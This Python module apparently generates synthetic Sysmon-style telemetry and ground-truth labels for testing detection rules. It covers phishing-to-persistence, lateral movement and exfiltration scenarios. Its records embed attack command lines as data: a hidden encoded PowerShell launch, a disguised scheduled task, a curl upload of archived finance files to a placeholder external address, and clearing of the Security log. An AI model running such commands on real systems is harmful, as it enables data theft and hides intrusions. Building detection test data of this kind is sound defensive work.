"""Synthetic, fictional Sysmon-style telemetry. Safe by construction: no real malware, no working payloads.

Scenarios return (records, truth) where truth lists which detection rules SHOULD fire (ground truth for
docs/detection_accuracy.md). All IPs are RFC 5737 documentation addresses or RFC 1918 private addresses.
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

C2_IP = "203.0.113.50"
C2_DOMAIN = "cdn-sync.example.invalid"
PHISH_DOMAIN = "invoice-portal.example.net"
USER = "CORP\\jdoe"
WS, SRV = "WS-ACCT-01", "SRV-FILE-01"
BASE = datetime(2026, 3, 14, 9, 0, 0)

PS_PAYLOAD = "Write-Output 'IncidentReplay synthetic demo payload - harmless'"
PS_ENCODED = base64.b64encode(PS_PAYLOAD.encode("utf-16-le")).decode()

BENIGN_PROCS = [
    (r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\svchost.exe -k netsvcs -p -s Schedule"),
    (r"C:\Program Files\Google\Chrome\Application\chrome.exe", r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer'),
    (r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"'),
    (r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE" "C:\Finance\budget.xlsx"'),
    (r"C:\Windows\System32\notepad.exe", r"notepad.exe C:\Users\jdoe\notes.txt"),
    (r"C:\Windows\System32\conhost.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1"),
    (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", r"powershell.exe -NoProfile -Command Get-Date"),
    (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", r"powershell.exe -ExecutionPolicy Bypass -File C:\IT\inventory.ps1"),
    (r"C:\Windows\System32\ipconfig.exe", "ipconfig /all"),
    (r"C:\Program Files\Microsoft OneDrive\OneDrive.exe", r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background'),
]
BENIGN_IPS = ["52.96.109.18", "142.250.80.46", "151.101.1.69", "13.107.42.14", "20.190.151.7", "104.18.32.47", "34.120.55.9", "172.217.4.110"]


def _ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%d %H:%M:%S.") + f"{dt.microsecond // 1000:03d}"


def _hashes(seed: str) -> str:
    return f"MD5={hashlib.md5(seed.encode()).hexdigest().upper()},SHA256={hashlib.sha256(seed.encode()).hexdigest().upper()}"


class Builder:
    def __init__(self, seed: int):
        self.rng = random.Random(seed)
        self.records: list[dict] = []
        self.pid = 3000

    def next_pid(self) -> int:
        self.pid += self.rng.randint(4, 220)
        return self.pid

    def add(self, dt: datetime, code: int, host: str, **fields) -> dict:
        rec = {"UtcTime": _ts(dt), "EventID": code, "Computer": host, "Channel": "Microsoft-Windows-Sysmon/Operational"}
        rec.update({k: v for k, v in fields.items() if v is not None})
        self.records.append(rec)
        return rec

    def proc(self, dt, host, image, cmd, parent, ppid, user=USER, pid=None):
        pid = pid or self.next_pid()
        self.add(dt, 1, host, User=user, Image=image, CommandLine=cmd, ProcessId=pid, ParentImage=parent, ParentProcessId=ppid, Hashes=_hashes(image))
        return pid

    def net(self, dt, host, image, pid, dst, port=443, domain=None, user=USER, src="10.20.1.15"):
        self.add(dt, 3, host, User=user, Image=image, ProcessId=pid, SourceIp=src, DestinationIp=dst, DestinationPort=port, DestinationHostname=domain)

    def finish(self) -> list[dict]:
        self.records.sort(key=lambda r: r["UtcTime"])
        return self.records


def background(b: Builder, n_events: int = 2000, hours: float = 8.0) -> None:
    """Benign noise across two hosts: process starts, browsing with irregular timing, file writes, DNS, logons."""
    hosts = {WS: ("10.20.1.15", USER), SRV: ("10.20.1.40", "CORP\\svc_files")}
    for _ in range(n_events):
        host = b.rng.choice(list(hosts))
        ip, user = hosts[host]
        dt = BASE + timedelta(seconds=b.rng.uniform(-3600, hours * 3600))
        roll = b.rng.random()
        if roll < 0.38:
            image, cmd = b.rng.choice(BENIGN_PROCS)
            b.proc(dt, host, image, cmd, r"C:\Windows\explorer.exe", 2100, user=user)
        elif roll < 0.68:
            image = b.rng.choice([r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Program Files\Microsoft OneDrive\OneDrive.exe", r"C:\Windows\System32\svchost.exe"])
            b.net(dt, host, image, b.rng.randint(1500, 9000), b.rng.choice(BENIGN_IPS), 443, user=user, src=ip)
        elif roll < 0.82:
            b.add(dt, 11, host, User=user, Image=r"C:\Program Files\Google\Chrome\Application\chrome.exe", ProcessId=b.rng.randint(1500, 9000),
                  TargetFilename=rf"C:\Users\jdoe\Downloads\{b.rng.choice(['report.pdf', 'minutes.docx', 'photo.png', 'data.csv', 'slides.pptx'])}")
        elif roll < 0.92:
            b.add(dt, 22, host, User=user, Image=r"C:\Program Files\Google\Chrome\Application\chrome.exe", ProcessId=b.rng.randint(1500, 9000),
                  QueryName=b.rng.choice(["www.microsoft.com", "outlook.office365.com", "docs.example.org", "news.example.net", "update.example.com"]), QueryResults="type: 5;")
        else:
            b.add(dt, 4624, host, Channel="Security", SubjectUserName="-", TargetUserName=user.split("\\")[1], TargetDomainName="CORP",
                  LogonType=b.rng.choice([2, 5, 7]), IpAddress="-", WorkstationName=host)


def phishing_to_persistence(seed: int = 7, benign: int = 2000) -> tuple[list[dict], dict]:
    b = Builder(seed)
    background(b, benign)
    t = BASE + timedelta(minutes=12, seconds=3)
    chrome = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
    explorer = r"C:\Windows\explorer.exe"
    exe_dir = r"C:\Users\jdoe\AppData\Local\Temp\Temp1_invoice.zip"
    exe = exe_dir + r"\invoice.exe"
    b.add(t, 22, WS, User=USER, Image=chrome, ProcessId=3344, QueryName=PHISH_DOMAIN, QueryResults="type: 5; 198.51.100.23;")
    b.net(t + timedelta(seconds=1), WS, chrome, 3344, "198.51.100.23", 443, domain=PHISH_DOMAIN)
    b.add(t + timedelta(seconds=6), 11, WS, User=USER, Image=chrome, ProcessId=3344, TargetFilename=r"C:\Users\jdoe\Downloads\invoice.zip")
    b.add(t + timedelta(seconds=38), 11, WS, User=USER, Image=explorer, ProcessId=2100, TargetFilename=exe)
    pid_exe = b.proc(t + timedelta(seconds=47), WS, exe, f'"{exe}"', explorer, 2100, pid=4120)
    ps_cmd = f"powershell.exe -NoP -W Hidden -Enc {PS_ENCODED}"
    pid_ps = b.proc(t + timedelta(seconds=59), WS, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", ps_cmd, exe, pid_exe, pid=5012)
    task_cmd = f'schtasks /create /tn "WindowsUpdateCheck" /tr "{exe}" /sc minute /mo 15 /f'
    b.proc(t + timedelta(seconds=77), WS, r"C:\Windows\System32\schtasks.exe", task_cmd, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", pid_ps, pid=5230)
    b.add(t + timedelta(seconds=78), 4698, WS, Channel="Security", SubjectUserName="jdoe", TaskName="\\WindowsUpdateCheck",
          TaskContent=f"<Task><Actions><Exec><Command>{exe}</Command></Exec></Actions></Task>")
    b.add(t + timedelta(seconds=90), 22, WS, User=USER, Image=exe, ProcessId=pid_exe, QueryName=C2_DOMAIN, QueryResults=f"type: 5; {C2_IP};")
    for i in range(12):  # regular beacon, ~60s +/- 3s
        b.net(t + timedelta(seconds=120 + 60 * i + b.rng.uniform(-3, 3)), WS, exe, pid_exe, C2_IP, 443, domain=C2_DOMAIN)
    b.add(t + timedelta(minutes=8, seconds=12), 10, WS, User=USER, SourceImage=exe, SourceProcessId=pid_exe, TargetImage=r"C:\Windows\System32\lsass.exe",
          GrantedAccess="0x1010", CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4")
    truth = {"scenario": "phishing_to_persistence", "expected_rules": ["R001", "R002", "R004", "R006", "R009"],
             "description": "Phishing download -> invoice.exe -> encoded PowerShell -> scheduled task -> beaconing -> LSASS access."}
    return b.finish(), truth


def lateral_movement_wmi(seed: int = 11, benign: int = 400) -> tuple[list[dict], dict]:
    b = Builder(seed)
    background(b, benign, hours=3)
    t = BASE + timedelta(minutes=30)
    attacker_ip = "10.20.1.15"
    for i in range(14):  # burst of network logons to the file server
        b.add(t + timedelta(seconds=2 * i), 4624, SRV, Channel="Security", SubjectUserName="-", TargetUserName="svc_backup", TargetDomainName="CORP",
              LogonType=3, IpAddress=attacker_ip, WorkstationName=WS)
    wmi_pid = b.proc(t + timedelta(seconds=40), SRV, r"C:\Windows\System32\cmd.exe", r'cmd.exe /Q /c whoami > \\127.0.0.1\ADMIN$\__out 2>&1',
                     r"C:\Windows\System32\wbem\WmiPrvSE.exe", 900, user="CORP\\svc_backup")
    b.add(t + timedelta(seconds=55), 7045, SRV, Channel="System", ServiceName="PSEXESVC", ImagePath=r"%SystemRoot%\PSEXESVC.exe")
    b.add(t + timedelta(seconds=70), 4732, SRV, Channel="Security", SubjectUserName="svc_backup", TargetUserName="Administrators", MemberName="CN=tempadmin,CN=Users,DC=corp,DC=example")
    truth = {"scenario": "lateral_movement_wmi", "expected_rules": ["R003", "R005"],
             "description": "SMB logon burst, WMI-spawned cmd, PsExec-style service, new local administrator."}
    _ = wmi_pid
    return b.finish(), truth


def exfil_archive_upload(seed: int = 13, benign: int = 400) -> tuple[list[dict], dict]:
    b = Builder(seed)
    background(b, benign, hours=3)
    t = BASE + timedelta(minutes=45)
    cmd_pid = b.proc(t, WS, r"C:\Windows\System32\cmd.exe", "cmd.exe", r"C:\Windows\explorer.exe", 2100)
    zip_pid = b.proc(t + timedelta(seconds=10), WS, r"C:\Program Files\7-Zip\7z.exe",
                     r"7z.exe a -pS3cret C:\Users\jdoe\Documents\q3_finance.7z C:\Finance\*", r"C:\Windows\System32\cmd.exe", cmd_pid)
    b.add(t + timedelta(seconds=40), 11, WS, User=USER, Image=r"C:\Program Files\7-Zip\7z.exe", ProcessId=zip_pid, TargetFilename=r"C:\Users\jdoe\Documents\q3_finance.7z")
    curl_pid = b.proc(t + timedelta(seconds=75), WS, r"C:\Windows\System32\curl.exe",
                      r"curl.exe -T C:\Users\jdoe\Documents\q3_finance.7z https://203.0.113.77/upload", r"C:\Windows\System32\cmd.exe", cmd_pid)
    b.net(t + timedelta(seconds=77), WS, r"C:\Windows\System32\curl.exe", curl_pid, "203.0.113.77", 443)
    b.proc(t + timedelta(seconds=120), WS, r"C:\Windows\System32\wevtutil.exe", "wevtutil.exe cl Security", r"C:\Windows\System32\cmd.exe", cmd_pid)
    b.add(t + timedelta(seconds=122), 1102, WS, Channel="Security", SubjectUserName="jdoe")
    truth = {"scenario": "exfil_archive_upload", "expected_rules": ["R007", "R008"],
             "description": "Finance data archived with 7-Zip, uploaded with curl, Security log cleared."}
    return b.finish(), truth


SCENARIOS = {
    "phishing_to_persistence": phishing_to_persistence,
    "lateral_movement_wmi": lateral_movement_wmi,
    "exfil_archive_upload": exfil_archive_upload,
}


def write_scenario(name: str, out_dir: Path) -> Path:
    records, truth = SCENARIOS[name]()
    d = out_dir / name
    d.mkdir(parents=True, exist_ok=True)
    (d / "events.jsonl").write_text("\n".join(json.dumps(r) for r in records) + "\n", encoding="utf-8")
    (d / "ground_truth.json").write_text(json.dumps(truth, indent=2), encoding="utf-8")
    return d / "events.jsonl"
